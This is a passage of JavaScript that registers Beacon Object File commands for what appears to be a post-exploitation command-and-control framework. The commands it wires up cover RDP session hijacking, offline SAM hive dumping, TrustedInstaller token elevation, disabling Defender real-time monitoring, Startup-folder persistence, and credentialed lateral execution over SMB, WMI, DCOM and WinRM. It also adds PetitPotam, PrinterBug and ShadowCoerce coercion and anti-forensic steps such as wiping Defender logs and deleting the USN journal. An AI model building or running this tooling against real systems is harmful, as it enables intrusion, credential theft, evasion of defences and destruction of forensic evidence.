    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "adminsdcheck")}"`, "BOF: adminsdcheck");
});

var cmd_minifilterenum = ax.create_command("bof-minifilterenum", "List live minifilters, altitudes and attached volumes", "bof-minifilterenum");
cmd_minifilterenum.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "minifilterenum")}"`, "BOF: minifilterenum");
});

var cmd_callbackenum = ax.create_command("bof-callbackenum", "Map the kernel callback surface and security drivers", "bof-callbackenum");
cmd_callbackenum.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "callbackenum")}"`, "BOF: callbackenum");
});

var cmd_etwenum = ax.create_command("bof-etwenum", "Enumerate ETW sessions and enabled providers", "bof-etwenum");
cmd_etwenum.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "etwenum")}"`, "BOF: etwenum");
});

var cmd_wdstatus = ax.create_command("bof-wdstatus", "Defender service, protection, ASR, signature and exclusion status", "bof-wdstatus");
cmd_wdstatus.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "wdstatus")}"`, "BOF: wdstatus");
});

var cmd_amsilist = ax.create_command("bof-amsilist", "List AMSI providers and AMSI/AV modules in this process", "bof-amsilist");
cmd_amsilist.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "amsilist")}"`, "BOF: amsilist");
});

var cmd_ppllist = ax.create_command("bof-ppllist", "List protected processes and their PPL/PP level", "bof-ppllist");
cmd_ppllist.addArgString("mode", "Empty for protected only, or all", "");
cmd_ppllist.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr", [parsed_json["mode"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "ppllist")}" ${params}`, "BOF: ppllist");
});

var cmd_shimdb = ax.create_command("bof-shimdb", "Inventory shim databases, custom shims and per-app layers", "bof-shimdb");
cmd_shimdb.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "shimdb")}"`, "BOF: shimdb");
});

var cmd_bamdump = ax.create_command("bof-bamdump", "Dump BAM/DAM per-user execution history", "bof-bamdump");
cmd_bamdump.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "bamdump")}"`, "BOF: bamdump");
});

var cmd_amcachehunt = ax.create_command("bof-amcachehunt", "Inventory Amcache.hve entries, hashes and timestamps", "bof-amcachehunt");
cmd_amcachehunt.addArgString("path", "Hive path (empty = %SystemRoot%\\AppCompat\\Programs\\Amcache.hve)", "");
cmd_amcachehunt.addArgString("filter", "Case-insensitive substring filter", "");
cmd_amcachehunt.addArgInt("max", "Maximum entries per section", 100);
cmd_amcachehunt.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr,cstr,int", [parsed_json["path"], parsed_json["filter"], parsed_json["max"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "amcachehunt")}" ${params}`, "BOF: amcachehunt");
});

var cmd_prefetchlist = ax.create_command("bof-prefetchlist", "Parse Prefetch files: run counts, last runs, loaded files", "bof-prefetchlist");
cmd_prefetchlist.addArgString("filter", "Case-insensitive .pf name filter", "");
cmd_prefetchlist.addArgInt("max", "Maximum files to parse (newest first)", 30);
cmd_prefetchlist.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr,int", [parsed_json["filter"], parsed_json["max"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "prefetchlist")}" ${params}`, "BOF: prefetchlist");
});

var cmd_syscachehive = ax.create_command("bof-syscachehive", "Parse ShimCache/AppCompatCache from the live or offline SYSTEM hive", "bof-syscachehive");
cmd_syscachehive.addArgString("path", "Offline SYSTEM hive path (empty = live registry)", "");
cmd_syscachehive.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr", [parsed_json["path"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "syscachehive")}" ${params}`, "BOF: syscachehive");
});

/* ------------------------------------------------------------------ */
/* Third batch: recon, session, credential and evasion additions       */
/* ------------------------------------------------------------------ */

var cmd_detecthooks = ax.create_command("bof-detecthooks", "Compare live module exports against the on-disk image to flag inline hooks", "bof-detecthooks ntdll.dll");
cmd_detecthooks.addArgString("module", "Module to scan (empty = ntdll.dll)", "");
cmd_detecthooks.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr", [parsed_json["module"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "detecthooks")}" ${params}`, "BOF: detecthooks");
});

var cmd_findobjects = ax.create_command("bof-findobjects", "Find named kernel objects or loaded modules across processes", "bof-findobjects mutant Global\\MyMutex");
cmd_findobjects.addArgString("kind", true, "mutant, event, semaphore or module");
cmd_findobjects.addArgString("name", "Name substring (empty = any object of this type)", "");
cmd_findobjects.addArgString("max", "Maximum hits (default 200)", "");
cmd_findobjects.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr,cstr,cstr", [parsed_json["kind"], parsed_json["name"], parsed_json["max"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "findobjects")}" ${params}`, "BOF: findobjects");
});

var cmd_consolehist = ax.create_command("bof-consolehist", "Read PowerShell PSReadLine history and Win+R RunMRU history", "bof-consolehist 300");
cmd_consolehist.addArgString("max", "Maximum lines per history file (default 300)", "");
cmd_consolehist.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr", [parsed_json["max"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "consolehist")}" ${params}`, "BOF: consolehist");
});

var cmd_installedapps = ax.create_command("bof-installedapps", "Enumerate installed applications from the Uninstall registry keys", "bof-installedapps \"Visual Studio\"");
cmd_installedapps.addArgString("filter", "Filter on display name or publisher", "");
cmd_installedapps.addArgString("max", "Maximum applications to show (default 400)", "");
cmd_installedapps.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr,cstr", [parsed_json["filter"], parsed_json["max"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "installedapps")}" ${params}`, "BOF: installedapps");
});

var cmd_shadowstack_check = ax.create_command("bof-shadowstack-check", "Report whether CET user-mode shadow stack is active", "bof-shadowstack-check");
cmd_shadowstack_check.setPreHook(function (id, cmdline) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "shadowstack-check")}"`, "BOF: shadowstack-check");
});

var cmd_clipboard_monitor = ax.create_command("bof-clipboard-monitor", "Poll the clipboard for new text over a bounded window", "bof-clipboard-monitor 30 500 20");
cmd_clipboard_monitor.addArgString("seconds", "Observation window in seconds (default 30)", "");
cmd_clipboard_monitor.addArgString("interval", "Poll interval in milliseconds (default 500)", "");
cmd_clipboard_monitor.addArgString("max", "Maximum new items to capture (default 20)", "");
cmd_clipboard_monitor.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr,cstr,cstr", [parsed_json["seconds"], parsed_json["interval"], parsed_json["max"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "clipboard-monitor")}" ${params}`, "BOF: clipboard-monitor");
});

var cmd_rdphijack = ax.create_command("bof-rdphijack", "List RDP sessions and hijack a target session into yours (SYSTEM)", "bof-rdphijack 2 1");
cmd_rdphijack.addArgString("target", "Victim session ID to hijack (empty = list only)", "");
cmd_rdphijack.addArgString("source", "Your session ID (required to redirect)", "");
cmd_rdphijack.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr,cstr", [parsed_json["target"], parsed_json["source"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "rdphijack")}" ${params}`, "BOF: rdphijack");
});

var cmd_sam_ntload = ax.create_command("bof-sam-ntload", "Mount an offline SAM/SYSTEM hive with NtLoadKey and dump it", "bof-sam-ntload C:\\Windows\\Temp\\SAM");
cmd_sam_ntload.addArgString("hive", true, "Hive file to mount");
cmd_sam_ntload.addArgString("mount", "Mount name under HKLM (default BOF_NTLOAD)", "");
cmd_sam_ntload.addArgString("subkey", "Subkey to dump inside the hive", "");
cmd_sam_ntload.addArgString("max", "Maximum values per key (default 200)", "");
cmd_sam_ntload.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr,cstr,cstr,cstr", [parsed_json["hive"], parsed_json["mount"], parsed_json["subkey"], parsed_json["max"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "sam-ntload")}" ${params}`, "BOF: sam-ntload");
});

var cmd_privkit = ax.create_command("bof-privkit", "Local privilege-escalation triage: token, UAC, autologon and service paths", "bof-privkit");
cmd_privkit.setPreHook(function (id, cmdline) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "privkit")}"`, "BOF: privkit");
});

var cmd_elevate_trusted = ax.create_command("bof-elevate-trusted", "Launch a process with the TrustedInstaller service token", "bof-elevate-trusted cmd.exe /c whoami /priv");
cmd_elevate_trusted.addArgString("command", "Command line to run (empty = cmd.exe /c whoami /priv)", "");
cmd_elevate_trusted.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr", [parsed_json["command"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "elevate-trusted")}" ${params}`, "BOF: elevate-trusted");
});

var cmd_stomp_pe = ax.create_command("bof-stomp-pe", "Zero the DOS/PE header of a loaded module", "bof-stomp-pe payload.dll");
cmd_stomp_pe.addArgString("module", true, "Loaded module name");
cmd_stomp_pe.addArgString("bytes", "Number of header bytes to zero (default 0x1000)", "");
cmd_stomp_pe.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr,cstr", [parsed_json["module"], parsed_json["bytes"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "stomp-pe")}" ${params}`, "BOF: stomp-pe");
});

var cmd_parentless = ax.create_command("bof-parentless", "Spawn a process with a disposable parent, then orphan it", "bof-parentless C:\\Windows\\System32\\cmd.exe /c whoami");
cmd_parentless.addArgString("command", true, "Executable to launch");
cmd_parentless.addArgString("args", "Arguments for the executable", "");
cmd_parentless.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr,cstr", [parsed_json["command"], parsed_json["args"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "parentless")}" ${params}`, "BOF: parentless");
});

var cmd_wdtoggle = ax.create_command("bof-wdtoggle", "Toggle Defender real-time monitoring through the Defender WMI provider", "bof-wdtoggle off 60");
cmd_wdtoggle.addArgString("mode", true, "off or on");
cmd_wdtoggle.addArgString("seconds", "Re-enable after N seconds (off mode only)", "");
cmd_wdtoggle.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr,cstr", [parsed_json["mode"], parsed_json["seconds"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "wdtoggle")}" ${params}`, "BOF: wdtoggle");
});

var cmd_startup_lnk = ax.create_command("bof-startup-lnk", "Write a shortcut into a Startup folder for logon persistence", "bof-startup-lnk C:\\Users\\Public\\payload.exe \"\" Updater.lnk user");
cmd_startup_lnk.addArgString("target", true, "Shortcut target executable");
cmd_startup_lnk.addArgString("arguments", "Target arguments", "");
cmd_startup_lnk.addArgString("name", "Shortcut file name (empty = target basename)", "");
cmd_startup_lnk.addArgString("scope", "user or all (default user)", "");
cmd_startup_lnk.addArgString("workdir", "Working directory", "");
cmd_startup_lnk.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr,cstr,cstr,cstr,cstr", [parsed_json["target"], parsed_json["arguments"], parsed_json["name"], parsed_json["scope"], parsed_json["workdir"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "startup-lnk")}" ${params}`, "BOF: startup-lnk");
});

var cmd_delegationcheck = ax.create_command("bof-delegationcheck", "Enumerate unconstrained, constrained and resource-based delegation", "bof-delegationcheck");
cmd_delegationcheck.addArgString("base", "Search base DN (empty = defaultNamingContext)", "");
cmd_delegationcheck.addArgString("max", "Maximum objects to show (default 200)", "");
cmd_delegationcheck.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr,cstr", [parsed_json["base"], parsed_json["max"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "delegationcheck")}" ${params}`, "BOF: delegationcheck");
});

var cmd_tokenvault = ax.create_command("bof-tokenvault", "Persistent token store: store, list, use, exec, drop, clear", "bof-tokenvault list");
cmd_tokenvault.addArgString("operation", true, "store, list, use, exec, drop, clear, revert or whoami");
cmd_tokenvault.addArgString("name", "Entry name (for store/use/exec/drop)", "");
cmd_tokenvault.addArgString("extra", "Source PID for store, or command line for exec", "");
cmd_tokenvault.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr,cstr,cstr", [parsed_json["operation"], parsed_json["name"], parsed_json["extra"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "tokenvault")}" ${params}`, "BOF: tokenvault");
});

/* ------------------------------------------------------------------ */
/* Explicit-credential lateral execution                               */
/* ------------------------------------------------------------------ */

var cmd_smbexecas = ax.create_command("bof-smbexecas", "Run a command with supplied credentials (local run-as or remote SCM)", "bof-smbexecas bob password123 C:\\Windows\\Temp\\beacon.exe");
cmd_smbexecas.addArgString("username", true, "Account name (DOMAIN\\user or user@domain also works)");
cmd_smbexecas.addArgString("password", true, "Account password");
cmd_smbexecas.addArgString("command", true, "Command line to run");
cmd_smbexecas.addArgString("target", "Remote host (empty = run locally as the user)", "");
cmd_smbexecas.addArgString("domain", "Domain (empty = parse from username or local)", "");
cmd_smbexecas.addArgString("service", "Service name for remote execution", "bofsmbexecas");
cmd_smbexecas.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr,cstr,cstr,cstr,cstr,cstr", [parsed_json["username"], parsed_json["password"], parsed_json["command"], parsed_json["target"], parsed_json["domain"], parsed_json["service"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "smbexecas")}" ${params}`, "BOF: smbexecas");
});

var cmd_wmiexecas = ax.create_command("bof-wmiexecas", "Run a command with supplied credentials (local run-as or remote WMI)", "bof-wmiexecas bob password123 \"cmd.exe /c whoami\" DC01");
cmd_wmiexecas.addArgString("username", true, "Account name (DOMAIN\\user or user@domain also works)");
cmd_wmiexecas.addArgString("password", true, "Account password");
cmd_wmiexecas.addArgString("command", true, "Command line to run");
cmd_wmiexecas.addArgString("target", "Remote host (empty = run locally as the user)", "");
cmd_wmiexecas.addArgString("domain", "Domain (empty = parse from username or local)", "");
cmd_wmiexecas.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr,cstr,cstr,cstr,cstr", [parsed_json["username"], parsed_json["password"], parsed_json["command"], parsed_json["target"], parsed_json["domain"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "wmiexecas")}" ${params}`, "BOF: wmiexecas");
});

var cmd_dcomexecas = ax.create_command("bof-dcomexecas", "Run a command with supplied credentials (local run-as or remote DCOM)", "bof-dcomexecas bob password123 cmd.exe \"/c whoami\" DC01");
cmd_dcomexecas.addArgString("username", true, "Account name (DOMAIN\\user or user@domain also works)");
cmd_dcomexecas.addArgString("password", true, "Account password");
cmd_dcomexecas.addArgString("command", true, "Executable to launch");
cmd_dcomexecas.addArgString("arguments", "Arguments for the executable", "");
cmd_dcomexecas.addArgString("target", "Remote host (empty = run locally as the user)", "");
cmd_dcomexecas.addArgString("domain", "Domain (empty = parse from username or local)", "");
cmd_dcomexecas.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr,cstr,cstr,cstr,cstr,cstr", [parsed_json["username"], parsed_json["password"], parsed_json["command"], parsed_json["arguments"], parsed_json["target"], parsed_json["domain"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "dcomexecas")}" ${params}`, "BOF: dcomexecas");
});

var cmd_scshellas = ax.create_command("bof-scshellas", "Reconfigure a remote service with supplied credentials", "bof-scshellas bob password123 Browser \"cmd.exe /c whoami\" DC01");
cmd_scshellas.addArgString("username", true, "Account name (DOMAIN\\user or user@domain also works)");
cmd_scshellas.addArgString("password", true, "Account password");
cmd_scshellas.addArgString("service", true, "Existing service to reconfigure");
cmd_scshellas.addArgString("command", true, "Command line to run");
cmd_scshellas.addArgString("target", true, "Remote host");
cmd_scshellas.addArgString("domain", "Domain (empty = parse from username or local)", "");
cmd_scshellas.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr,cstr,cstr,cstr,cstr,cstr", [parsed_json["username"], parsed_json["password"], parsed_json["service"], parsed_json["command"], parsed_json["target"], parsed_json["domain"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "scshellas")}" ${params}`, "BOF: scshellas");
});

var cmd_winrm_execas = ax.create_command("bof-winrm-execas", "Run a command over WS-Man with supplied credentials", "bof-winrm-execas bob password123 DC01 \"whoami\"");
cmd_winrm_execas.addArgString("username", true, "Account name");
cmd_winrm_execas.addArgString("password", true, "Account password");
cmd_winrm_execas.addArgString("host", true, "Hostname, host:port or WS-Man URL");
cmd_winrm_execas.addArgString("command", true, "Command to run");
cmd_winrm_execas.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr,cstr,cstr,cstr", [parsed_json["host"], parsed_json["command"], parsed_json["username"], parsed_json["password"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "winrm-exec")}" ${params}`, "BOF: winrm-execas");
});

/* ------------------------------------------------------------------ */
/* Fourth batch: recon, coercion, GPO, LAPS, injection, cleanup        */
/* ------------------------------------------------------------------ */

function bof_noargs(name) {
    return function (id, cmdline) {
        ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, name)}"`, "BOF: " + name);
    };
}

var cmd_sccm_enum = ax.create_command("bof-sccm-enum", "Detect an SCCM/MECM client and dump site, MP and cache details", "bof-sccm-enum");
cmd_sccm_enum.setPreHook(bof_noargs("sccm-enum"));

var cmd_wsus_check = ax.create_command("bof-wsus-check", "Inspect WSUS/Windows Update policy and flag plaintext HTTP servers", "bof-wsus-check");
cmd_wsus_check.setPreHook(bof_noargs("wsus-check"));

var cmd_netscaler_check = ax.create_command("bof-netscaler-check", "Detect Citrix/NetScaler services, apps and directories", "bof-netscaler-check");
cmd_netscaler_check.setPreHook(bof_noargs("netscaler-check"));

var cmd_mdicheck = ax.create_command("bof-mdicheck", "Detect Microsoft Defender for Identity sensor artifacts", "bof-mdicheck");
cmd_mdicheck.setPreHook(bof_noargs("mdicheck"));

var cmd_aadj_info = ax.create_command("bof-aadj-info", "Dump raw Entra ID / Azure AD join and enrollment registry data", "bof-aadj-info");
cmd_aadj_info.setPreHook(bof_noargs("aadj-info"));

var cmd_azuread_enum = ax.create_command("bof-azuread-enum", "Summarise Entra ID join, tenant and enrollment state", "bof-azuread-enum");
cmd_azuread_enum.setPreHook(bof_noargs("azuread-enum"));

var cmd_mitm6_check = ax.create_command("bof-mitm6-check", "Assess IPv6, LLMNR and WPAD settings for mitm6 viability", "bof-mitm6-check");
cmd_mitm6_check.setPreHook(bof_noargs("mitm6-check"));

var cmd_printercap = ax.create_command("bof-printercap", "Enumerate printer drivers and monitors as hijack candidates", "bof-printercap");
cmd_printercap.setPreHook(bof_noargs("printercap"));

var cmd_bitlocker_status = ax.create_command("bof-bitlocker-status", "Query BitLocker volume protection and conversion status", "bof-bitlocker-status");
cmd_bitlocker_status.setPreHook(bof_noargs("bitlocker-status"));

var cmd_drivermap = ax.create_command("bof-drivermap", "Map loaded kernel drivers and flag known BYOVD candidates", "bof-drivermap");
cmd_drivermap.setPreHook(bof_noargs("drivermap"));

var cmd_cfi_check = ax.create_command("bof-cfi-check", "Report process exploit-mitigation policies (CFG/ACG/CIG/CET)", "bof-cfi-check");
cmd_cfi_check.setPreHook(bof_noargs("cfi-check"));

var cmd_rop_gadget_scan = ax.create_command("bof-rop-gadget-scan", "Scan a loaded module for common ROP gadgets", "bof-rop-gadget-scan kernel32.dll");
cmd_rop_gadget_scan.addArgString("module", "Module name (empty = main executable)", "");
cmd_rop_gadget_scan.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr", [parsed_json["module"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "rop-gadget-scan")}" ${params}`, "BOF: rop-gadget-scan");
});

var cmd_exchangeversion = ax.create_command("bof-exchangeversion", "Identify local and AD-registered Exchange server versions", "bof-exchangeversion");
cmd_exchangeversion.setPreHook(bof_noargs("exchangeversion"));

var cmd_exchangeprivesc = ax.create_command("bof-exchangeprivesc", "Check the Exchange build against ProxyLogon fixes", "bof-exchangeprivesc");
cmd_exchangeprivesc.setPreHook(bof_noargs("exchangeprivesc"));

var cmd_spraycheck = ax.create_command("bof-spraycheck", "Read lockout policy and accounts with failed logons before spraying", "bof-spraycheck");
cmd_spraycheck.addArgString("base", "Search base (empty = default naming context)", "");
cmd_spraycheck.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr", [parsed_json["base"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "spraycheck")}" ${params}`, "BOF: spraycheck");
});

var cmd_foreignmembers = ax.create_command("bof-foreignmembers", "Enumerate foreign security principals and their group memberships", "bof-foreignmembers");
cmd_foreignmembers.setPreHook(bof_noargs("foreignmembers"));

var cmd_sidfiltercheck = ax.create_command("bof-sidfiltercheck", "Report trust attributes and SID-filtering state", "bof-sidfiltercheck");
cmd_sidfiltercheck.setPreHook(bof_noargs("sidfiltercheck"));

var cmd_laps2dump = ax.create_command("bof-laps2dump", "Read Windows LAPS msLAPS-Password and report encrypted blobs", "bof-laps2dump");
cmd_laps2dump.setPreHook(bof_noargs("laps2dump"));

var cmd_gpolinkcheck = ax.create_command("bof-gpolinkcheck", "Enumerate GPO links, order and enabled/enforced flags", "bof-gpolinkcheck");
cmd_gpolinkcheck.setPreHook(bof_noargs("gpolinkcheck"));

var cmd_gpoforcepush = ax.create_command("bof-gpoforcepush", "Run gpupdate locally to reapply policy", "bof-gpoforcepush /force");
cmd_gpoforcepush.addArgString("arguments", "Arguments passed to gpupdate.exe", "/force");
cmd_gpoforcepush.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr", [parsed_json["arguments"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "gpoforcepush")}" ${params}`, "BOF: gpoforcepush");
});

var cmd_gpoedit = ax.create_command("bof-gpoedit", "Edit a local policy registry value", "bof-gpoedit HKLM \"SOFTWARE\\Policies\\Microsoft\\Windows\\WindowsUpdate\\AU\" NoAutoUpdate dword 0");
cmd_gpoedit.addArgString("hive", true, "HKCU, HKLM, HKU, HKCR or HKCC");
cmd_gpoedit.addArgString("path", true, "Policy subkey path");
cmd_gpoedit.addArgString("value", true, "Value name");
cmd_gpoedit.addArgString("type", true, "sz, expand, dword or delete");
cmd_gpoedit.addArgString("data", true, "Value data (ignored for delete)");
cmd_gpoedit.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr,cstr,cstr,cstr,cstr", [parsed_json["hive"], parsed_json["path"], parsed_json["value"], parsed_json["type"], parsed_json["data"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "gpoedit")}" ${params}`, "BOF: gpoedit");
});

var cmd_petitpotam = ax.create_command("bof-petitpotam", "Coerce MS-EFSRPC authentication from a target to a listener", "bof-petitpotam DC01 10.0.0.5");
cmd_petitpotam.addArgString("target", true, "Target host or IP");
cmd_petitpotam.addArgString("listener", true, "Listener host or IP");
cmd_petitpotam.addArgString("pipe", "EFSRPC pipe (default lsarpc)", "");
cmd_petitpotam.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr,cstr,cstr", [parsed_json["target"], parsed_json["listener"], parsed_json["pipe"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "petitpotam")}" ${params}`, "BOF: petitpotam");
});

var cmd_printerbug = ax.create_command("bof-printerbug", "Coerce MS-RPRN printer change notification authentication", "bof-printerbug DC01 10.0.0.5");
cmd_printerbug.addArgString("target", true, "Target host or IP");
cmd_printerbug.addArgString("listener", true, "Listener host or IP");
cmd_printerbug.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr,cstr", [parsed_json["target"], parsed_json["listener"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "printerbug")}" ${params}`, "BOF: printerbug");
});

var cmd_shadowcoerce = ax.create_command("bof-shadowcoerce", "Coerce MS-FSRVP authentication from a target to a listener", "bof-shadowcoerce DC01 10.0.0.5");
cmd_shadowcoerce.addArgString("target", true, "Target host or IP");
cmd_shadowcoerce.addArgString("listener", true, "Listener host or IP");
cmd_shadowcoerce.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr,cstr", [parsed_json["target"], parsed_json["listener"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "shadowcoerce")}" ${params}`, "BOF: shadowcoerce");
});

var cmd_webdav_trigger = ax.create_command("bof-webdav-trigger", "Force WebClient authentication to a WebDAV listener", "bof-webdav-trigger 10.0.0.5 80");
cmd_webdav_trigger.addArgString("host", true, "WebDAV listener host or IP");
cmd_webdav_trigger.addArgString("port", "Listener port", "80");
cmd_webdav_trigger.addArgString("secure", "Set to https for @SSL@443 style binding", "");
cmd_webdav_trigger.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr,cstr,cstr", [parsed_json["host"], parsed_json["port"], parsed_json["secure"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "webdav-trigger")}" ${params}`, "BOF: webdav-trigger");
});

var cmd_smbrelay_check = ax.create_command("bof-smbrelay-check", "Check whether a host requires SMB signing", "bof-smbrelay-check DC01");
cmd_smbrelay_check.addArgString("target", "Target host or IP (empty = local registry)", "");
cmd_smbrelay_check.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr", [parsed_json["target"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "smbrelay-check")}" ${params}`, "BOF: smbrelay-check");
});

var cmd_mplog_wipe = ax.create_command("bof-mplog-wipe", "Delete Defender MPLog files and clear Defender channels", "bof-mplog-wipe");
cmd_mplog_wipe.addArgString("extra", "Additional directory to wipe", "");
cmd_mplog_wipe.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr", [parsed_json["extra"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "mplog-wipe")}" ${params}`, "BOF: mplog-wipe");
});

var cmd_filedel_secure = ax.create_command("bof-filedel-secure", "Overwrite and delete a file", "bof-filedel-secure C:\\temp\\secret.txt 2");
cmd_filedel_secure.addArgString("path", true, "File to overwrite and delete");
cmd_filedel_secure.addArgString("passes", "Overwrite passes (1-8)", "2");
cmd_filedel_secure.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr,cstr", [parsed_json["path"], parsed_json["passes"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "filedel-secure")}" ${params}`, "BOF: filedel-secure");
});

var cmd_usnjrnl_stomp = ax.create_command("bof-usnjrnl-stomp", "Delete the NTFS USN change journal on a volume", "bof-usnjrnl-stomp C:");
cmd_usnjrnl_stomp.addArgString("volume", "Volume letter or mount point", "C:");
cmd_usnjrnl_stomp.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr", [parsed_json["volume"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "usnjrnl-stomp")}" ${params}`, "BOF: usnjrnl-stomp");
});

var cmd_ads_write = ax.create_command("bof-ads-write", "Write a file into an NTFS alternate data stream", "bof-ads-write C:\\temp\\host.txt payload C:\\temp\\payload.bin");
cmd_ads_write.addArgString("target", true, "Base file that owns the stream");
cmd_ads_write.addArgString("stream", true, "Stream name");
cmd_ads_write.addArgString("source", true, "Local file to write");
cmd_ads_write.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr,cstr,cstr", [parsed_json["target"], parsed_json["stream"], parsed_json["source"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "ads-write")}" ${params}`, "BOF: ads-write");
});

var cmd_ads_exec = ax.create_command("bof-ads-exec", "Stage an alternate data stream to a temp file and run it", "bof-ads-exec C:\\temp\\host.txt payload");
cmd_ads_exec.addArgString("target", true, "Base file that owns the stream");
cmd_ads_exec.addArgString("stream", true, "Stream name");
cmd_ads_exec.addArgString("arguments", "Command-line arguments", "");
cmd_ads_exec.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr,cstr,cstr", [parsed_json["target"], parsed_json["stream"], parsed_json["arguments"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "ads-exec")}" ${params}`, "BOF: ads-exec");
});

var cmd_certstore_drop = ax.create_command("bof-certstore-drop", "Stage a certificate or raw blob in a certificate store", "bof-certstore-drop C:\\temp\\blob.bin user My");
cmd_certstore_drop.addArgString("payload", true, "File to stage");
cmd_certstore_drop.addArgString("scope", "user or machine", "user");
cmd_certstore_drop.addArgString("store", "Certificate store name", "My");
cmd_certstore_drop.setPreHook(function (id, cmdline, parsed_json) {
